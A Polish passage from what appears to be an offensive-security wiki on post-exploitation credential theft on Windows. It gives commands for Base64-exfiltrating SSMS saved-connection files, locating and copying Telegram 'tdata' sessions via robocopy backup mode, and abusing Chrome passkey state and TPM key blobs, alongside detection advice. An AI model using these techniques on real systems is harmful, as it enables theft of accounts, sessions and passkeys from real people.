SQL Server Management Studio (SSMS) przechowuje zapisane informacje o połączeniach w pliku `sqlstudio.bin` przypisanym do użytkownika. Specjalne narzędzia do zrzutu danych mogą analizować ten plik i odzyskiwać zapisane dane uwierzytelniające SQL. W powłokach, które zwracają tylko wynik polecenia, plik jest często wykradany przez zakodowanie go w Base64 i wypisanie na standardowe wyjście.<sup>[[1]](#references)</sup>

```cmd
certutil -encode sqlstudio.bin sqlstudio.b64
type sqlstudio.b64
```

Po stronie operatora odtwórz plik i lokalnie uruchom narzędzie do zrzutu danych, aby odzyskać dane uwierzytelniające:

```bash
base64 -d sqlstudio.b64 > sqlstudio.bin
```

## <span class="translation-source-anchor" id="browser-session-and-cookie-theft-via-chrome-devtools-protocol"></span>Kradzież sesji przeglądarki i plików cookie za pośrednictwem protokołu Chrome DevTools

{{#ref}}
../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md#enabling-cdp-inside-a-live-chromium-process
{{#endref}}

## <span class="translation-source-anchor" id="telegram-desktop-tdata-session-theft"></span>Kradzież sesji Telegram Desktop z katalogu `tdata`

Telegram Desktop przechowuje informacje o autoryzacji i stanie konta w swoim katalogu **`tdata`** . Skopiowaną sesję można załadować za pomocą zgodnego narzędzia, aby uwierzytelnić się bez hasła do konta, dopóki autoryzacja pozostaje ważna; jeśli włączono szyfrowanie danych lokalnych, złodziej musi również znać kod dostępu. Uwierzytelniona sesja może następnie ujawnić dane identyfikacyjne, metadane dialogów i członkostwa, wiadomości oraz pliki multimedialne do pobrania.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="discovery-and-acquisition"></span>Wykrywanie i pozyskiwanie

Przeszukuj zarówno układy instalacyjne, jak i przenośne; nazwy pakietów Microsoft Store są różne, więc wylicz katalogi pakietów zawierające `TelegramMessenge` i sprawdź ich podkatalog `LocalCache\Roaming`.<sup>[[10]](#references)</sup>

```powershell
# Standard Telegram Desktop installation
$env:APPDATA + '\Telegram Desktop\tdata'

# Microsoft Store packages
Get-ChildItem "$env:LOCALAPPDATA\Packages" -Directory |
  Where-Object Name -Like '*TelegramMessenge*' |
  ForEach-Object { Get-ChildItem "$($_.FullName)\LocalCache\Roaming" -Recurse -Directory -Filter tdata -ErrorAction SilentlyContinue }

# Portable/nonstandard copies (expensive and noisy)
Get-ChildItem C:\ -Recurse -Directory -Filter tdata -ErrorAction SilentlyContinue
```

Jeśli zwykły odczyt się nie powiedzie, a token procesu **już zawiera i ma włączone** `SeBackupPrivilege`, dostęp uwzględniający kopie zapasowe stanowi rozwiązanie awaryjne; nie uzyskuje on tego uprawnienia ani nie podnosi uprawnień procesu. `CreateFileW` z `FILE_FLAG_BACKUP_SEMANTICS` może zażądać semantyki tworzenia/przywracania kopii zapasowych i ominąć kontrole zabezpieczeń plików, jeśli token ma wymagane uprawnienia, ale sama flaga nie przełamuje niezgodnej blokady współdzielenia.<sup>[[10]](#references)[[11]](#references)</sup>

W przypadku aktywnych, zablokowanych plików utwórz/odczytaj kopię **Volume Shadow Copy**; w przypadku plików blokowanych przez ACL użyj `robocopy /B`, które działa w trybie kopii zapasowej i omija listy ACL plików oraz katalogów.<sup>[[10]](#references)[[12]](#references)</sup>

```cmd
whoami /priv
robocopy "%APPDATA%\Telegram Desktop\tdata" "C:\Temp\tdata" /E /B
```

Implant oszczędzający przepustowość może najpierw przesłać wyłącznie spis ścieżek plików, otrzymać identyfikator migawki oraz ścieżki już przechowywane przez C2 i przesłać tylko brakujące pliki. Dlatego niewielkie, przyrostowe transfery po rekurencyjnym wyliczeniu zawartości `tdata` nadal mogą oznaczać skuteczną kradzież sesji.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-containment"></span>Wykrywanie i reagowanie

Koreluj rekurencyjny dostęp do `tdata` przez proces inny niż Telegram z włączeniem `SeBackupPrivilege`, otwieraniem plików z semantyką kopii zapasowej, aktywnością VSS lub procesem potomnym `robocopy.exe` używającym `/B`. Szukaj też szybkiego wyliczania zawartości zarówno `%APPDATA%`, jak i `%LOCALAPPDATA%\Packages`, po którym następują połączenia wychodzące z tego samego procesu. Po naruszeniu bezpieczeństwa użyj **Ustawienia → Urządzenia** (lub **Prywatność i bezpieczeństwo → Aktywne sesje**), aby zakończyć nierozpoznane sesje; samo włączenie weryfikacji dwuetapowej nie unieważnia wcześniej skradzionej autoryzacji.<sup>[[10]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="passkeys--webauthn-credential-theft-from-chrome-on-windows"></span>Kradzież kluczy dostępu / poświadczeń WebAuthn z Chrome w systemie Windows

Jeśli uzyskano możliwość wykonywania kodu jako **użytkownik będący ofiarą** na hoście Windows korzystającym z **Chrome i kluczy dostępu synchronizowanych przez Menedżera haseł Google**, klucze dostępu stają się interesującym celem po eksploatacji, nawet **bez uprawnień administratora/SYSTEM**.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="interesting-local-artifacts"></span>Interesujące artefakty lokalne

```text
%LocalAppData%\Google\Chrome\User Data\<Profile>\Sync Data\LevelDB
%LocalAppData%\Google\Chrome\User Data\<Profile>\passkey_enclave_state
```

- **`Sync Data\LevelDB`** przechowuje zakodowane w protobuf rekordy **`WebauthnCredentialSpecifics`** . Proces działający jako ten sam użytkownik może wyliczyć **identyfikator RP**, **nazwę użytkownika**, **identyfikator poświadczenia** oraz zaszyfrowane dane klucza prywatnego synchronizowanych kluczy dostępu.<sup>[[5]](#references)</sup>
- **`passkey_enclave_state`** przechowuje stan rejestracji lokalnego urządzenia, taki jak **`wrapped_identity_private_key`** , oraz opakowany sekret używany do odzyskiwania synchronizowanych poświadczeń.<sup>[[4]](#references)</sup>

Szybka wstępna analiza:

```powershell
Get-ChildItem "$env:LOCALAPPDATA\Google\Chrome\User Data" -Recurse -Force |
  Where-Object { $_.FullName -match 'passkey_enclave_state|Sync Data\\LevelDB' } |
  Select-Object FullName, Length, LastWriteTime
```

### <span class="translation-source-anchor" id="tpm-bound-key-blobs-can-still-be-abused-as-a-local-signing-oracle"></span>Obiekty blob kluczy powiązanych z TPM nadal mogą być nadużywane jako lokalna usługa podpisywania

Jeśli przeglądarka eksportuje klucz tożsamości obsługiwany przez TPM jako **`NCRYPT_OPAQUE_KEY_BLOB`** i zapisuje ten obiekt blob w stanie dostępnym dla użytkownika, złośliwe oprogramowanie **nie** musi wyodrębniać surowego klucza prywatnego. Może po prostu ponownie zaimportować obiekt blob na **tym samym komputerze** i poprosić lokalny TPM o podpisanie danych kontrolowanych przez atakującego:<sup>[[4]](#references)[[6]](#references)</sup>

```c
NCryptOpenStorageProvider(...)
NCryptImportKey(..., NCRYPT_OPAQUE_KEY_BLOB, ...)
NCryptSignHash(...)
```

Oznacza to, że **powiązanie sprzętowe uniemożliwia eksport poza urządzenie, ale nie użycie przez tego samego użytkownika na przejętym punkcie końcowym**.

### <span class="translation-source-anchor" id="practical-abuse-paths"></span>Praktyczne ścieżki nadużyć

1. **Przekazywanie klucza dostępu / tożsamości urządzenia**<sup>[[4]](#references)</sup>
   - Wylicz `WebauthnCredentialSpecifics` z bazy LevelDB Chrome'a.
   - Rozpocznij logowanie za pomocą klucza dostępu i uzyskaj nową wartość challenge WebAuthn.
   - Użyj skradzionego bloku `wrapped_identity_private_key` na module TPM ofiary, aby podpisać powiązanie żądania uwierzytelniacza w chmurze.
   - Przekaż zwrócone potwierdzenie stronie ufającej.
   - Jest to szczególnie cenne, gdy RP akceptuje `userVerification=preferred` lub nie odrzuca potwierdzeń z **`UV=0`**.
2. **Przejęcie oczekującego klucza UV**<sup>[[4]](#references)</sup>
   - Wymuś ponowną rejestrację, usuwając `passkey_enclave_state` lub wysyłając prawidłowo podpisaną operację `device/forget`.
   - Jeśli po rejestracji urządzenie pozostanie w stanie **`uv_key_pending`**, zarejestruj klucz publiczny UV kontrolowany przez atakującego.
   - Jeśli dostawca nie weryfikuje atestacji / pochodzenia nowego klucza UV z bezpiecznego sprzętu, późniejsze podpisy z klucza atakującego są traktowane jako **`UV=1`**.
3. **Kradzież odzyskiwania klucza głównego / SDS**<sup>[[4]](#references)</sup>
   - Wymuś odzyskiwanie lub ponowne dołączenie, aby Chrome pobrał zsynchronizowany klucz główny passkey.
   - Obserwuj ponowne tworzenie/modyfikację `passkey_enclave_state`, a następnie zrzut pamięci Chrome, gdy jawny **sekret domeny bezpieczeństwa (SDS)** znajduje się w pamięci.
   - Użyj odzyskanego SDS do odszyfrowania zaszyfrowanych pól we wszystkich rekordach `WebauthnCredentialSpecifics` i odzyskania przenośnych kluczy prywatnych WebAuthn.

### <span class="translation-source-anchor" id="dfir--detection-ideas"></span>Pomysły na DFIR / wykrywanie

- Monitoruj **usuwanie/ponowne tworzenie** `passkey_enclave_state`.<sup>[[4]](#references)</sup>
- Generuj alerty o nietypowym dostępie do **`Sync Data\LevelDB`** Chrome'a przez procesy inne niż przeglądarka.
- Generuj alerty o **zrzutach pamięci Chrome'a** lub podejrzanym dostępie międzyprocesowym do pamięci.
- Zbadaj powtarzające się monity o **kod PIN odzyskiwania Google Password Manager** lub nieoczekiwane ponowne rejestrowanie.
- Pamiętaj, że wartość WebAuthn **`signCount`** często nie jest przydatna w przypadku zsynchronizowanych kluczy dostępu, ponieważ może pozostać stała, przez co klasyczne wykrywanie klonów jest mało skuteczne.
## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Unit 42 – Dochodzenie w sprawie wieloletnich, niewykrytych operacji wymierzonych w sektory o wysokiej wartości](https://unit42.paloaltonetworks.com/cl-unk-1068-targets-critical-sectors/)
- [2] [0xdf – HTB/VulnLab JobTwo: phishing z makrem VBA w Wordzie przez SMTP → odszyfrowanie danych uwierzytelniających hMailServer → Veeam CVE-2023-27532 z uprawnieniami SYSTEM](https://0xdf.gitlab.io/2026/01/27/htb-jobtwo.html)
- [3] [Check Point Research – Wewnątrz Ink Dragon: ujawnienie sieci przekaźników i mechanizmów działania tajnej operacji ofensywnej](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [4] [Unit 42 – Przejmij klucz dostępu: nowa powierzchnia ataku w uwierzytelnianiu bezhasłowym](https://unit42.paloaltonetworks.com/passwordless-authentication-security-risks/)
- [5] [Chromium – `webauthn_credential_specifics.proto`](https://chromium.googlesource.com/chromium/src/+/main/components/sync/protocol/webauthn_credential_specifics.proto)
- [6] [Microsoft – `NCryptCreatePersistedKey` / magazyn kluczy CNG](https://learn.microsoft.com/en-us/windows/win32/api/ncrypt/nf-ncrypt-ncryptcreatepersistedkey)
- [7] [0xWord – Hacking Windows: ataki na systemy i sieci Microsoft](https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html)
- [8] [Jak naprawdę działa magazyn danych Active Directory: wnętrze NTDS.dit (część 1)](https://blog.chrisse.se/?p=762)
- [9] [en.hackndo.com – zdalne zrzucanie haseł z LSASS](https://en.hackndo.com/remote-lsass-dump-passwords)
- [10] [Kaspersky Securelist – Armored Likho rozszerza swój arsenał cyberprzestępczy o zestaw narzędzi Still](https://securelist.com/armored-likho-still-toolkit/121033)
- [11] [Microsoft Learn – funkcja CreateFileW i `FILE_FLAG_BACKUP_SEMANTICS`](https://learn.microsoft.com/en-us/windows/win32/api/fileapi/nf-fileapi-createfilew)
- [12] [Microsoft Learn – tryb kopii zapasowej Robocopy `/B`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/robocopy)
- [13] [FAQ Telegrama – kończenie aktywnych sesji](https://telegram.org/faq)
- [14] [Microsoft Learn: zdalna ochrona poświadczeń i ograniczona administracja](https://learn.microsoft.com/en-us/windows/security/identity-protection/remote-credential-guard)
- [15] [Microsoft Learn: ochrona poświadczeń i zarządzanie nimi](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/credentials-protection-and-management)
- [16] [S12 DumpNTDS.cpp](https://github.com/S12cybersecurity/HandleRedirect/blob/main/DumpNTDS/DumpNTDS/DumpNTDS.cpp)
- [17] [VMkatz – obsługiwane dane wejściowe i szybki start](https://github.com/nikaiw/VMkatz)
- [18] [0xdf – HTB: Checkpoint](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html)
- [19] [Unit 42 – QUIC i covert: nowe RAT-y oparte na HTTP/3 atakują rządy Azji Południowo-Wschodniej](https://unit42.paloaltonetworks.com/custom-rats-target-southeast-asia-governments)
